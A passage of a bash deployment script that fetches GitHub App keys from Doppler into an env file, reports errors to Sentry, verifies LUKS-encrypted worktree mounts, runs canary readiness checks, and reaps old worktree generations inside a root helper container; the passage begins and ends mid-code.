  if [ "$_gak_grc" -le 1 ] && _gak_tmp=$(mktemp "$1.gak.XXXXXX") \
    && printf '%s\n%s\n' "$_gak_rest" "$_gak_line" > "$_gak_tmp" && mv -f "$_gak_tmp" "$1"; then
    _gak_tmp=
  else
    if [ -n "$_gak_tmp" ]; then rm -f "$_gak_tmp"; fi
    _gak_tmp=
    GITHUB_APP_KEY_FETCH=merge_failed
    github_app_key_emit merge_failed error "stage=write grep_rc=$_gak_grc"
    unset _gak_dl _gak_line _gak_rest
    return 2
  fi
  GITHUB_APP_KEY_SOURCE=isolated
  GITHUB_APP_KEY_FETCH=ok
  github_app_key_emit ok info "len=${#_gak_line} attempts=$_gak_try"
  unset _gak_dl _gak_line _gak_rest
  # ADR-350 (Wave 3B PR 1): optional least-privilege customer App key overlay from the same
  # isolated Tier-B project. Runs ONLY when non-secret numeric CUSTOMER_GITHUB_APP_ID is present
  # in prd, so unprovisioned hosts incur zero extra Doppler calls and ops deploys never degrade.
  # Any soleur/prd-planted CUSTOMER_GITHUB_APP_PRIVATE_KEY is stripped on unprovisioned/failed paths.
  if grep -qE '^CUSTOMER_GITHUB_APP_ID=[1-9][0-9]*$' "$1" 2>/dev/null; then
    _cgak_try=1
    while :; do
      _cgak_rc=0
      _cgak_sent=$(printf '\036')
      _cgak_raw=$(DOPPLER_TOKEN="$GITHUB_APP_DOPPLER_TOKEN" timeout -k 5 20 doppler secrets get CUSTOMER_GITHUB_APP_PRIVATE_KEY --plain --raw --project soleur-github-app --config prd 2>/dev/null; printf '%s%s' "$_cgak_sent" "$?")
      _cgak_rc=${_cgak_raw##*"$_cgak_sent"}
      _cgak_raw=${_cgak_raw%"$_cgak_sent$_cgak_rc"}
      case $_cgak_rc in '' | *[!0-9]*) _cgak_rc=1 ;; esac
      if [ "$_cgak_rc" -eq 0 ] || [ "$_cgak_try" -ge "$_gak_max" ]; then break; fi
      sleep $((_cgak_try * _gak_bo))
      _cgak_try=$((_cgak_try + 1))
    done
    _cgak_line=
    if [ "$_cgak_rc" -eq 0 ] && [ -n "$_cgak_raw" ]; then
      _cgak_line="CUSTOMER_GITHUB_APP_PRIVATE_KEY=$(printf '%s' "$_cgak_raw" | python3 -c 'import sys; d=sys.stdin.buffer.read(); d=d[:-1] if d.endswith(b"\n") else d; sys.stdout.write(d.decode("ascii").replace("\\", "\\\\").replace("\r", "\\r").replace("\n", "\\n"))' 2>/dev/null)"
    fi
    unset _cgak_raw
    _cgak_n=$(printf '%s\n' "$_cgak_line" | grep -cE '^CUSTOMER_GITHUB_APP_PRIVATE_KEY=.') || _cgak_n=0
    if [ "$_cgak_rc" -ne 0 ] || [ "$_cgak_n" -ne 1 ]; then
      _gak_strip_customer_key "$1"
      github_app_key_emit customer_fetch_failed error "rc=$_cgak_rc key_lines=$_cgak_n attempts=$_cgak_try"
    else
      _cgak_grc=0
      _cgak_rest=$(grep -vE '^CUSTOMER_GITHUB_APP_PRIVATE_KEY=' "$1") || _cgak_grc=$?
      if [ "$_cgak_grc" -le 1 ] \
        && printf '%s\n%s\n' "$_cgak_rest" "$_cgak_line" | _gak_write_env_atomic "$1"; then
        github_app_key_emit customer_ok info "len=${#_cgak_line} attempts=$_cgak_try"
      else
        _gak_strip_customer_key "$1"
        github_app_key_emit customer_merge_failed error "grep_rc=$_cgak_grc"
      fi
      unset _cgak_rest
    fi
    unset _cgak_line _cgak_sent _cgak_try
  else
    _gak_strip_customer_key "$1"
  fi
  return 0
}

# _gak_write_env_atomic <env-file>: atomically replaces <env-file> from stdin via 0600 same-dir tempfile.
_gak_write_env_atomic() {
  python3 -I -c 'import os, sys, tempfile
target = sys.argv[1]
data = sys.stdin.buffer.read()
d = os.path.dirname(os.path.abspath(target))
fd, tmp = tempfile.mkstemp(prefix=".cgak.", dir=d)
try:
    with os.fdopen(fd, "wb") as fh:
        fh.write(data)
    os.chmod(tmp, 0o600)
    os.replace(tmp, target)
except Exception:
    try:
        os.unlink(tmp)
    except OSError:
        pass
    raise
' "$1" 2>/dev/null
}

# _gak_strip_customer_key <env-file>: fail-closed strip of any soleur/prd-planted
# CUSTOMER_GITHUB_APP_PRIVATE_KEY when Tier-B overlay is skipped or failed (ADR-350).
# No-op (zero writes) when the env-file contains no CUSTOMER_GITHUB_APP_PRIVATE_KEY line.
_gak_strip_customer_key() {
  grep -qE '^CUSTOMER_GITHUB_APP_PRIVATE_KEY=' "$1" 2>/dev/null || return 0
  _sgak_grc=0
  _sgak_rest=$(grep -vE '^CUSTOMER_GITHUB_APP_PRIVATE_KEY=' "$1") || _sgak_grc=$?
  if [ "$_sgak_grc" -le 1 ]; then
    printf '%s\n' "$_sgak_rest" | _gak_write_env_atomic "$1" || true
  fi
  unset _sgak_rest _sgak_grc
}

# github_app_key_present <env-file>: exactly one GITHUB_APP_PRIVATE_KEY line, neither empty nor the
# eviction sentinel — the no-network half of the key check.
github_app_key_present() {
  [ "$(grep -c '^GITHUB_APP_PRIVATE_KEY=' "$1" 2>/dev/null)" = 1 ] || return 1
  ! grep -qxE 'GITHUB_APP_PRIVATE_KEY=(EVICTED_SEE_ADR_241)?' "$1"
}
# <<< github-app-key-overlay <<<

# github_app_key_emit <classification> <level> [detail]: ci-deploy.sh's half of the shared overlay
# block's emitter contract (the boot path defines its own). journald always; a Sentry event
# (feature=ci-deploy, op=github-app-key) for warning/error. Best-effort, fail-open under set -e.
github_app_key_emit() {
  local cls="$1" level="$2" detail="${3:-}" payload
  logger -t "$LOG_TAG" "GITHUB_APP_KEY: class=$cls level=$level${detail:+ $detail}" || true
  [[ "$level" == info ]] && return 0
  if [[ -n "${SENTRY_INGEST_DOMAIN:-}" && -n "${SENTRY_PROJECT_ID:-}" && -n "${SENTRY_PUBLIC_KEY:-}" ]]; then
    payload="$(jq -nc --arg c "$cls" --arg l "$level" --arg d "$detail" --arg t "${TAG:-}" \
      '{message: ("github app key " + $c), level: $l, platform: "other", logger: "ci-deploy",
        tags: {feature: "ci-deploy", op: "github-app-key", classification: $c},
        extra: {detail: $d, tag: $t}}' 2>/dev/null)" || return 0
    curl --disable --noproxy '*' -s -o /dev/null --max-time 10 -X POST \
      "https://${SENTRY_INGEST_DOMAIN}/api/${SENTRY_PROJECT_ID}/store/" \
      -H "Content-Type: application/json" \
      -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=${SENTRY_PUBLIC_KEY}" \
      -d "$payload" 2>/dev/null \
      || logger -t "$LOG_TAG" "GITHUB_APP_KEY: Sentry POST failed" || true
  fi
  return 0
}

# -----------------------------------------------------------------------------
# Per-generation LUKS worktrees & session transcripts (#13365, ADR-068 addendum)
# -----------------------------------------------------------------------------

# worktrees_luks_emit <reason> <level> [detail]: journald always (Vector Source 4 -> Better Stack);
# best-effort Sentry POST (feature=workspaces-luks, op=workspaces-luks-drift) on non-info levels,
# routing through existing sentry_alert.workspaces_luks_drift without new Terraform alert resources.
worktrees_luks_emit() {
  local reason="$1" level="$2" detail="${3:-}" payload host_tag
  logger -t "$LOG_TAG" "WORKTREES_LUKS: reason=${reason} level=${level}${detail:+ ${detail}}" || true
  [[ "$level" == info ]] && return 0
  if [[ -n "${SENTRY_INGEST_DOMAIN:-}" && -n "${SENTRY_PROJECT_ID:-}" && -n "${SENTRY_PUBLIC_KEY:-}" ]]; then
    host_tag="${HOST_ID:-$(hostname 2>/dev/null || echo unknown)}"
    payload="$(jq -nc --arg r "$reason" --arg l "$level" --arg d "$detail" --arg t "${TAG:-}" --arg h "$host_tag" \
      '{message: ("worktrees LUKS " + $r), level: $l, platform: "other", logger: "ci-deploy",
        tags: {feature: "workspaces-luks", op: "workspaces-luks-drift", reason: $r, host: $h},
        extra: {detail: $d, tag: $t}}' 2>/dev/null)" || return 0
    curl --disable --noproxy '*' -sf -o /dev/null --max-time 10 -X POST \
      "https://${SENTRY_INGEST_DOMAIN}/api/${SENTRY_PROJECT_ID}/store/" \
      -H "Content-Type: application/json" \
      -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=${SENTRY_PUBLIC_KEY}" \
      -d "$payload" 2>/dev/null \
      || logger -t "$LOG_TAG" "WORKTREES_LUKS: Sentry POST failed" || true
  fi
  return 0
}

# Shape guard matching PLUGIN_MOUNT_DIR: root helper containers (soleur-worktrees-prep /
# soleur-worktrees-reap) mutate/delete children under WORKTREE_HOST_ROOT as uid 0, so pin
# WORKTREE_HOST_ROOT to exact /mnt/data/worktrees (unless harness-only ALLOW_UNSAFE=1) and
# refuse symlinks on the root or its parent. Returns 1 on failure; callers decide abort vs warn.
validate_worktree_host_root() {
  local _wtr="${WORKTREE_HOST_ROOT%/}" _parent=""
  if [[ -z "$_wtr" || "$_wtr" == *..* ]]; then
    echo "WORKTREES_MOUNT_UNSAFE: refusing worktrees operation — WORKTREE_HOST_ROOT='$WORKTREE_HOST_ROOT' is empty or contains '..'" >&2
    logger -t "$LOG_TAG" "DEPLOY_ABORT: WORKTREES_MOUNT_UNSAFE WORKTREE_HOST_ROOT='$WORKTREE_HOST_ROOT' refused by shape guard" || true
    return 1
  fi
  if [[ "${WORKTREE_HOST_ROOT_ALLOW_UNSAFE:-0}" != "1" && "$_wtr" != "/mnt/data/worktrees" ]]; then
    echo "WORKTREES_MOUNT_UNSAFE: refusing worktrees operation — WORKTREE_HOST_ROOT='$WORKTREE_HOST_ROOT' must equal /mnt/data/worktrees" >&2
    logger -t "$LOG_TAG" "DEPLOY_ABORT: WORKTREES_MOUNT_UNSAFE WORKTREE_HOST_ROOT='$WORKTREE_HOST_ROOT' refused by shape guard" || true
    return 1
  fi
  _parent="$(dirname "$_wtr")"
  if [[ -L "$_wtr" || -L "$_parent" ]]; then
    echo "WORKTREES_MOUNT_UNSAFE: refusing worktrees operation — symlink detected at '$_wtr' or '$_parent'" >&2
    logger -t "$LOG_TAG" "DEPLOY_ABORT: WORKTREES_MOUNT_UNSAFE symlink detected WORKTREE_HOST_ROOT='$WORKTREE_HOST_ROOT'" || true
    return 1
  fi
  return 0
}

# verify_worktrees_luks_mount <phase> <target> [gen]: fail-closed host-side LUKS source verification.
# Refuses unless findmnt confirms the mount backing <target> is /dev/mapper/workspaces.
# webhook.service (ProtectSystem=strict + ReadWritePaths=/mnt/data) creates stacked mounts in
# /proc/self/mountinfo; findmnt prints oldest-first, so tail -n 1 reads the kernel-served top layer
# (matching cloud-init-inngest.yml).
verify_worktrees_luks_mount() {
  local phase="$1" target="$2" gen="${3:-}" src
  src="$("$FINDMNT_BIN" -no SOURCE --target "$target" 2>/dev/null | tail -n 1 | tr -d '[:space:]' || true)"
  if [[ "$src" != "$WORKTREES_LUKS_EXPECTED_SOURCE" ]]; then
    echo "DEPLOY_ABORT: worktrees_luks_not_mounted phase=${phase} target=${target} source=${src:-<empty>} expected=${WORKTREES_LUKS_EXPECTED_SOURCE}" >&2
    logger -t "$LOG_TAG" "DEPLOY_ABORT: worktrees_luks_not_mounted phase=${phase} target=${target} source=${src:-<empty>} expected=${WORKTREES_LUKS_EXPECTED_SOURCE}${gen:+ gen=${gen}}" || true
    worktrees_luks_emit "worktrees_luks_not_mounted" "error" "phase=${phase} target=${target} source=${src:-<empty>}${gen:+ gen=${gen}}"
    final_write_state 1 "worktrees_luks_not_mounted"
    return 1
  fi
  logger -t "$LOG_TAG" "WORKTREES_LUKS_CHECK: ok phase=${phase} target=${target} source=${src}${gen:+ gen=${gen}}" || true
  return 0
}

# prepare_worktrees_gen_dir <phase> <gen>: validates root shape + parent LUKS mount (preventing
# first-deploy ENOENT on /mnt/data/worktrees), creates + chowns 1001:1001 disjoint sibling dirs
# (<gen>/worktrees and <gen>/claude/projects, R-PR3-CLAUDE-MOUNT) via one-shot single-line root
# helper container (zero sudoers expansion), and re-verifies LUKS. Returns 1 on failure.
prepare_worktrees_gen_dir() {
  local phase="$1" gen="$2" parent_dir
  if [[ ! "$gen" =~ ^(canary|prod)-[0-9]{8}T[0-9]{6}Z-[0-9]+$ ]]; then
    echo "DEPLOY_ABORT: worktrees_prep_failed invalid gen=${gen}" >&2
    logger -t "$LOG_TAG" "DEPLOY_ABORT: worktrees_prep_failed phase=${phase} gen=${gen} reason=invalid_gen" || true
    final_write_state 1 "worktrees_prep_failed"
    return 1
  fi
  if ! validate_worktree_host_root; then
    final_write_state 1 "worktrees_mount_unsafe"
    return 1
  fi
  parent_dir="$(dirname "${WORKTREE_HOST_ROOT%/}")"
  verify_worktrees_luks_mount "${phase}_parent" "$parent_dir" "$gen" || return 1
  if ! mkdir -p "$WORKTREE_HOST_ROOT"; then
    echo "DEPLOY_ABORT: worktrees_prep_failed mkdir_root phase=${phase} gen=${gen}" >&2
    logger -t "$LOG_TAG" "DEPLOY_ABORT: worktrees_prep_failed phase=${phase} gen=${gen} reason=mkdir_root" || true
    worktrees_luks_emit "worktrees_prep_failed" "error" "phase=${phase} gen=${gen} reason=mkdir_root"
    final_write_state 1 "worktrees_prep_failed"
    return 1
  fi
  verify_worktrees_luks_mount "${phase}_root" "$WORKTREE_HOST_ROOT" "$gen" || return 1
  docker rm -f soleur-worktrees-prep >/dev/null 2>&1 || true
  # Single physical line -c script required for docker-run-tuple.py closed-world tokenization.
  if ! docker run --rm --name soleur-worktrees-prep --network=none -u 0 --entrypoint /bin/sh \
       -v "$WORKTREE_HOST_ROOT":/worktrees-root \
       -e "WORKTREE_GEN=$gen" \
       "$VERIFIED_REF" -c 'set -eu; case "$WORKTREE_GEN" in ""|*/*|*..*) exit 2;; canary-*|prod-*) ;; *) exit 2;; esac; g="/worktrees-root/$WORKTREE_GEN"; if [ -L "$g" ] || [ -L "$g/worktrees" ] || [ -L "$g/claude" ] || [ -L "$g/claude/projects" ]; then exit 3; fi; mkdir -p "$g/worktrees" "$g/claude/projects"; chown -R 1001:1001 "$g"; chmod 0700 "$g" "$g/worktrees" "$g/claude" "$g/claude/projects"' 200>&-; then
    logger -t "$LOG_TAG" "DEPLOY_ABORT: worktrees_prep_failed phase=${phase} gen=${gen}" || true
    worktrees_luks_emit "worktrees_prep_failed" "error" "phase=${phase} gen=${gen}"
    final_write_state 1 "worktrees_prep_failed"
    return 1
  fi
  verify_worktrees_luks_mount "$phase" "${WORKTREE_HOST_ROOT%/}/${gen}" "$gen" || return 1
  return 0
}

# worktrees_luks_canary_check <gen>: probes loopback /internal/readyz inside the canary container.
# Evaluates .checks.workspaces_writable == true alongside the 4 worktree/transcript booleans directly
# so web-2 (HTTP 503 with workspaces_populated=false and workspaces_writable=true) passes when all 5
# checks are strict boolean true, while any false/non-boolean/unreachable/malformed check aborts promotion.
# Pre-PR-3b images (valid readyz JSON lacking worktrees_on_luks) pass as probe_absent ONLY when
# .checks.workspaces_writable == true (otherwise fail closed).
worktrees_luks_canary_check() {
  local gen="$1" raw="" rc=0 body="" http_code="" has_check="" ws_wr="" wt_luks="" wt_wr="" tr_luks="" tr_wr=""
  raw="$(docker exec soleur-web-platform-canary curl -sS --max-time 5 -w '\n%{http_code}' http://127.0.0.1:3000/internal/readyz 2>/dev/null)" || rc=$?
  if (( rc != 0 )) || [[ -z "$raw" ]]; then
    logger -t "$LOG_TAG" "DEPLOY_ROLLBACK: worktrees_luks_canary_failed reason=readyz_unreachable rc=${rc} gen=${gen}" || true
    worktrees_luks_emit "worktrees_luks_canary_failed" "error" "reason=readyz_unreachable rc=${rc} gen=${gen}"
    CANARY_FAIL_REASON="canary_worktrees_luks_failed"
    return 1
  fi
  if [[ "$raw" != *$'\n'* ]]; then
    logger -t "$LOG_TAG" "DEPLOY_ROLLBACK: worktrees_luks_canary_failed reason=readyz_malformed http=missing gen=${gen}" || true
    worktrees_luks_emit "worktrees_luks_canary_failed" "error" "reason=readyz_malformed http=missing gen=${gen}"
    CANARY_FAIL_REASON="canary_worktrees_luks_failed"
    return 1
  fi
  http_code="${raw##*$'\n'}"
  body="${raw%$'\n'*}"
  if [[ ! "$http_code" =~ ^(200|503)$ ]]; then
    logger -t "$LOG_TAG" "DEPLOY_ROLLBACK: worktrees_luks_canary_failed reason=readyz_unexpected_http http=${http_code} gen=${gen}" || true
    worktrees_luks_emit "worktrees_luks_canary_failed" "error" "reason=readyz_unexpected_http http=${http_code} gen=${gen}"
    CANARY_FAIL_REASON="canary_worktrees_luks_failed"
    return 1
  fi
  if ! printf '%s' "$body" | jq -e '(.checks | type) == "object"' >/dev/null 2>&1; then
    logger -t "$LOG_TAG" "DEPLOY_ROLLBACK: worktrees_luks_canary_failed reason=readyz_malformed http=${http_code} gen=${gen}" || true
    worktrees_luks_emit "worktrees_luks_canary_failed" "error" "reason=readyz_malformed http=${http_code} gen=${gen}"
    CANARY_FAIL_REASON="canary_worktrees_luks_failed"
    return 1
  fi
  ws_wr="$(printf '%s' "$body" | jq -r '.checks.workspaces_writable == true' 2>/dev/null || echo "false")"
  has_check="$(printf '%s' "$body" | jq -r '.checks | has("worktrees_on_luks")' 2>/dev/null || echo "false")"
  if [[ "$has_check" != "true" ]]; then
    if [[ "$ws_wr" != "true" ]]; then
      logger -t "$LOG_TAG" "DEPLOY_ROLLBACK: worktrees_luks_canary_failed reason=probe_absent_workspaces_unwritable http=${http_code} workspaces_writable=${ws_wr} gen=${gen}" || true
      worktrees_luks_emit "worktrees_luks_canary_failed" "error" "reason=probe_absent_workspaces_unwritable http=${http_code} workspaces_writable=${ws_wr} gen=${gen}"
      CANARY_FAIL_REASON="canary_worktrees_luks_failed"
      return 1
    fi
    logger -t "$LOG_TAG" -p user.warning "WORKTREES_LUKS_CANARY: probe_absent http=${http_code} workspaces_writable=true gen=${gen}" || true
    return 0
  fi
  wt_luks="$(printf '%s' "$body" | jq -r '.checks.worktrees_on_luks == true' 2>/dev/null || echo "false")"
  wt_wr="$(printf '%s' "$body" | jq -r '.checks.worktrees_writable == true' 2>/dev/null || echo "false")"
  tr_luks="$(printf '%s' "$body" | jq -r '.checks.transcripts_on_luks == true' 2>/dev/null || echo "false")"
  tr_wr="$(printf '%s' "$body" | jq -r '.checks.transcripts_writable == true' 2>/dev/null || echo "false")"
  if [[ "$ws_wr" == "true" && "$wt_luks" == "true" && "$wt_wr" == "true" && "$tr_luks" == "true" && "$tr_wr" == "true" ]]; then
    logger -t "$LOG_TAG" "WORKTREES_LUKS_CANARY: ok http=${http_code} workspaces_writable=true worktrees_on_luks=true worktrees_writable=true transcripts_on_luks=true transcripts_writable=true gen=${gen}" || true
    return 0
  fi
  logger -t "$LOG_TAG" "DEPLOY_ROLLBACK: worktrees_luks_canary_failed http=${http_code} workspaces_writable=${ws_wr} worktrees_on_luks=${wt_luks} worktrees_writable=${wt_wr} transcripts_on_luks=${tr_luks} transcripts_writable=${tr_wr} gen=${gen}" || true
  worktrees_luks_emit "worktrees_luks_canary_failed" "error" "http=${http_code} workspaces_writable=${ws_wr} worktrees_on_luks=${wt_luks} worktrees_writable=${wt_wr} transcripts_on_luks=${tr_luks} transcripts_writable=${tr_wr} gen=${gen}"
  CANARY_FAIL_REASON="canary_worktrees_luks_failed"
  return 1
}

# reap_worktrees_generations <mode> <target_gen>: idempotent cleanup of generation dirs under
# WORKTREE_HOST_ROOT via one-shot single-line root helper container. No mktemp (see WHY NO mktemp).
#   single <gen>: deletes ONLY <gen> (canary rollback / production_start_failed).
#   except <prod_gen>: deletes every generation-shaped child (first-boot|canary-*|prod-*) except
#     <prod_gen> (post-swap cleanup after prod confirmed running). The app container mounts
#     <gen>/worktrees as its WORKTREE_ROOT, so markers live at
#     <gen>/worktrees/.soleur-markers/<ws lowercased>/backup-pending-<hash> (server/git-data-markers.ts;
#     test/ci-deploy-marker-literal-parity.test.ts pins these literals to the TS constants).
#     A generation holding a backup-pending marker is RETAINED, narrowed to a KEEP list (#13975 D1,
#     CTO R4 + CLO M1): only <gen>/worktrees/<ws> and <gen>/worktrees/.soleur-markers/<ws> of each
#     marked ws stay. Everything else in it goes (all of <gen>/claude, every other working copy and
#     marker dir, every .dsar-export-*, .soleur-push, the .erased tombstones) and is counted as pruned_count. A ws
#     whose marker dir is a symlink, not a directory, unreadable or unstatable (per-ws probe error)
#     is kept (fail closed), and so is a working copy that is a symlink. A generation whose
#     worktrees / .soleur-markers path is a symlink, not a directory, unreadable, or whose absence
#     cannot be confirmed by listing its parent, is probe_failed (CLO G1): every working copy and
#     .soleur-markers stay whole except tombstoned workspaces (see Erasure below; fail closed: never
#     delete a working copy on a probe that could not read), but every other top-level entry of the generation (all of <gen>/claude) is deleted, and
#     so is every .dsar-export-* and .soleur-push (private copies of approved pushes, #14597) in <gen>/worktrees when that is a non-symlink directory the reap can
#     list. Each deletion counts in pruned_count.
#     Every delete, in every arm and in single mode, goes through the del helper: a failed rm
#     (EIO, EBUSY, EROFS) never aborts the set -eu script. It stops further deletion in THAT
#     generation, keeps it retained with reason delete_failed (whatever the delete left), and the
#     pass over the others continues. The marked/ws_probe_failed arm lists the generation first
#     (CLO H2 C2): if it cannot, nothing is removed from it. delete_failed_count (container summary,
#     WORKTREES_REAP line and the generation_retained_backup_pending detail) counts: each failed
#     delete (any mode); each generation that cannot be listed (probe_failed or
#     marked/ws_probe_failed); in a probe_failed generation, a real (non-symlink) worktrees or
#     .soleur-markers directory that cannot be listed, or one its parent lists but stat cannot see
#     (its tombstone stage was skipped; a symlink or non-directory is not counted); each .erased that
#     cannot be listed; a refused or failed tombstone write-ahead; a failed drop of a carried hash.
#     Erasure (CLO M2): writeWorkspaceErasureTombstone (server/git-data-markers.ts) leaves
#     <WORKTREE_ROOT>/.soleur-markers/.erased/<sha256 hex of the lowercased ws id> when a workspace
#     is erased. Tombstones are collected from EVERY generation (the active one included) first; any
#     retained <ws> (and its marker dir) whose sha256(lowercased name) matches is deleted, marker or
#     not, in probe_failed generations too (except as under Carry marks below). A generation whose .erased cannot be listed is kept as
#     probe_failed (its tombstones are unknown, so no working copy of it is touched; its claude goes).
#     Tombstone write-ahead (CLO ruling H2 C1, CTO esc2 J1-J3): the pass consumes the tombstones it
#     collects (they go with their generation), so BEFORE the deletion loop it writes every collected
#     hash missing from the ACTIVE generation's <gen>/worktrees/.soleur-markers/.erased/ there (dirs
#     0700 and files 0600 from umask 077 at creation, no chmod; noclobber create, so an existing
#     entry is never truncated and a dangling link is refused; chown -h 1001:1001, as
#     writeWorkspaceErasureTombstone does). Any symlinked path component, or a missing active
#     worktrees dir, refuses the write. A refused or failed write counts, and every generation that
#     holds a tombstone is then kept as probe_failed. A pass that ends with delete_failed_count = 0
#     drops the hashes it wrote (every tombstoned copy is gone); otherwise they stay, so a later reap
#     still reaches a tombstoned copy whose delete failed or could not be attempted. A pass that dies
#     mid-loop (reap_rc= below) leaves them in place too.
#     Carry marks (#14806): <ws>/carry-pending-<id> and carry-pending-live-<id> keep a copy like backup-pending does, but only when <id>
#     is this deploy's CARRY_ID (empty unless copies are carried). The live one also outweighs a tombstone: this deploy read the owner
#     as there, or could not read its answer. With an id, a tombstoned ws whose marker dir cannot be listed stays too, and so does a listed ws that the glob did not
#     give; each such look counts in delete_failed_count (one ws can count twice), so that the tombstones stay as well.
#     Retained generations emit generation_retained_backup_pending: warning, or error when >= 3 are
#     retained, any is probe_failed / ws_probe_failed / delete_failed, delete_failed_count > 0, or
#     any is older than 30 days by its name's timestamp (CLO M3; first-boot has none, so its age is
#     unknown and counts as stale). An except-mode container that exits non-zero (the pass did not
#     finish) emits it at error too, with reap_rc= and retained=unknown. Deleting a retained
#     generation is Operator-reserved.
reap_worktrees_generations() {
  local mode="$1" target_gen="$2" out="" rc=0 reaped_count="0" freed_bytes="0" src=""
  local retained_count="0" retained="" retained_level="warning" pruned_count="0" stale_count=0 delete_failed_count="0"
  local now_epoch="" gen_epoch="" entry="" entry_gen="" retained_entries=() carry_id="${CARRY_ID:-}"
  if [[ "$mode" != "single" && "$mode" != "except" ]]; then
    logger -t "$LOG_TAG" "WORKTREES_REAP_WARN: invalid mode=${mode}" || true
    return 1
  fi
  if ! validate_worktree_host_root; then
    logger -t "$LOG_TAG" "WORKTREES_REAP_WARN: refusing reap — unsafe WORKTREE_HOST_ROOT=${WORKTREE_HOST_ROOT}" || true
    return 1
  fi
  if [[ -L "$WORKTREE_HOST_ROOT" || ! -d "$WORKTREE_HOST_ROOT" ]]; then
    logger -t "$LOG_TAG" "WORKTREES_REAP_WARN: refusing reap — WORKTREE_HOST_ROOT missing or symlink (${WORKTREE_HOST_ROOT})" || true
    return 1
  fi
  # Never launch -u 0 on unmounted rootfs; tail -n 1 reads top stacked mount layer (webhook.service).
  src="$("$FINDMNT_BIN" -no SOURCE --target "$WORKTREE_HOST_ROOT" 2>/dev/null | tail -n 1 | tr -d '[:space:]' || true)"
  if [[ "$src" != "$WORKTREES_LUKS_EXPECTED_SOURCE" ]]; then
    logger -t "$LOG_TAG" "WORKTREES_REAP_WARN: refusing reap — LUKS not mounted target=${WORKTREE_HOST_ROOT} source=${src:-<empty>} expected=${WORKTREES_LUKS_EXPECTED_SOURCE}" || true
    return 1
  fi
  if [[ "$mode" == "except" ]]; then
    if [[ ! "$target_gen" =~ ^prod-[0-9]{8}T[0-9]{6}Z-[0-9]+$ ]]; then
      logger -t "$LOG_TAG" "WORKTREES_REAP_WARN: refusing except-mode reap for invalid target_gen=${target_gen}" || true
      return 1
    fi
    if [[ ! -d "${WORKTREE_HOST_ROOT%/}/${target_gen}" ]]; then
      logger -t "$LOG_TAG" "WORKTREES_REAP_WARN: refusing except-mode reap — active prod dir missing (${target_gen})" || true
      return 1
    fi
  else
    if [[ ! "$target_gen" =~ ^(canary|prod)-[0-9]{8}T[0-9]{6}Z-[0-9]+$ ]]; then
      logger -t "$LOG_TAG" "WORKTREES_REAP_WARN: refusing single-mode reap for invalid target_gen=${target_gen}" || true
      return 1
    fi
    if [[ ! -e "${WORKTREE_HOST_ROOT%/}/${target_gen}" && ! -L "${WORKTREE_HOST_ROOT%/}/${target_gen}" ]]; then
      return 0
    fi
  fi
  docker rm -f soleur-worktrees-reap >/dev/null 2>&1 || true
  # Single physical line -c script with docker run on its own line inside $(...) so
  # docker-run-tuple.py parses prefix=[] cleanly and no mktemp file is needed.
  out="$(
    docker run --rm --name soleur-worktrees-reap --network=none -u 0 --entrypoint /bin/sh \
      -v "$WORKTREE_HOST_ROOT":/worktrees-root \
      -e "REAP_MODE=$mode" \
      -e "TARGET_GEN=$target_gen" \
      -e "CARRY_ID=$carry_id" \
      "$VERIFIED_REF" -c 'set -eu; case "$TARGET_GEN" in ""|*/*|*..*) exit 2;; esac; nl=$(printf "\nx"); nl=${nl%x}; isin() { case "$nl$1$nl" in *"$nl$2$nl"*) return 0;; esac; return 1; }; low() { printf "%s" "$1" | tr "[:upper:]" "[:lower:]"; }; ers=""; tomb() { if [ -z "$ers" ]; then return 1; fi; i=$(low "$1"); h=$(printf "%s" "$i" | sha256sum | cut -c1-64); case "$h" in *[!0-9a-f]*|"") return 1;; esac; isin "$ers" "$h" || return 1; if [ -n "$CARRY_ID" ] && [ ! -L "$pm" ]; then if tl=$(ls -A -- "$pm/$i" 2>/dev/null); then if isin "$tl" "carry-pending-live-$CARRY_ID"; then return 1; fi; elif tl=$(ls -A -- "$pm" 2>/dev/null); then if isin "$tl" "$i"; then fl=$((fl + 1)); return 1; fi; elif [ -e "$pm" ] || [ -z "$wl" ] || isin "$wl" .soleur-markers; then fl=$((fl + 1)); return 1; fi; fi; return 0; }; fl=0; del() { if rm -rf -- "$1"; then return 0; fi; fl=$((fl + 1)); why=delete_failed; return 1; }; keep() { k=$((k + 1)); kept="$kept${kept:+,}$base:$why"; }; before=$(df -B1 --output=used /worktrees-root 2>/dev/null | tail -n 1 | tr -d "[:space:]"); case "$before" in ""|*[!0-9]*) before=0;; esac; c=0; k=0; pr=0; kept=""; if [ "$REAP_MODE" = single ]; then p="/worktrees-root/$TARGET_GEN"; if [ -e "$p" ] || [ -L "$p" ]; then base=$TARGET_GEN; if del "$p"; then c=1; else keep; fi; fi; elif [ "$REAP_MODE" = except ]; then bt=""; tg=""; nw=""; ae=""; for g in /worktrees-root/*; do gb=$(basename "$g"); case "$gb" in first-boot|canary-*|prod-*) ;; *) continue;; esac; te="$g/worktrees/.soleur-markers/.erased"; if [ -L "$g" ] || [ -L "$g/worktrees" ] || [ -L "$g/worktrees/.soleur-markers" ] || [ -L "$te" ] || [ ! -d "$te" ]; then continue; fi; if ! ls -A -- "$te" >/dev/null 2>&1; then fl=$((fl + 1)); bt="$bt$nl$gb"; continue; fi; for t in "$te"/*; do n=$(basename "$t"); case "$n" in *[!0-9a-f]*) continue;; esac; if [ "${#n}" -eq 64 ]; then ers="$ers$nl$n"; isin "$tg" "$gb" || tg="$tg$nl$gb"; fi; done; done; if [ -n "$ers" ]; then a="/worktrees-root/$TARGET_GEN/worktrees"; ae="$a/.soleur-markers/.erased"; wf=0; if [ -L "/worktrees-root/$TARGET_GEN" ] || [ -L "$a" ] || [ ! -d "$a" ]; then wf=1; else for x in "$a/.soleur-markers" "$ae"; do if [ -L "$x" ]; then wf=1; break; fi; [ -d "$x" ] || { ( umask 077; mkdir -- "$x" ) && chown -h 1001:1001 "$x"; } || { wf=1; break; }; done; fi; if [ "$wf" = 0 ]; then if [ -L "$ae" ] || [ ! -d "$ae" ]; then wf=1; else for h in $ers; do [ -e "$ae/$h" ] || [ -L "$ae/$h" ] || { ( umask 077; set -C; : > "$ae/$h" ) && chown -h 1001:1001 "$ae/$h" && nw="$nw$nl$h"; } || wf=1; done; fi; fi; if [ "$wf" = 1 ]; then fl=$((fl + 1)); bt="$bt$tg"; fi; fi; for d in /worktrees-root/*; do [ -e "$d" ] || [ -L "$d" ] || continue; base=$(basename "$d"); [ "$base" = "$TARGET_GEN" ] && continue; case "$base" in first-boot|canary-*|prod-*) ;; *) continue;; esac; if [ -L "$d" ]; then if del "$d"; then c=$((c + 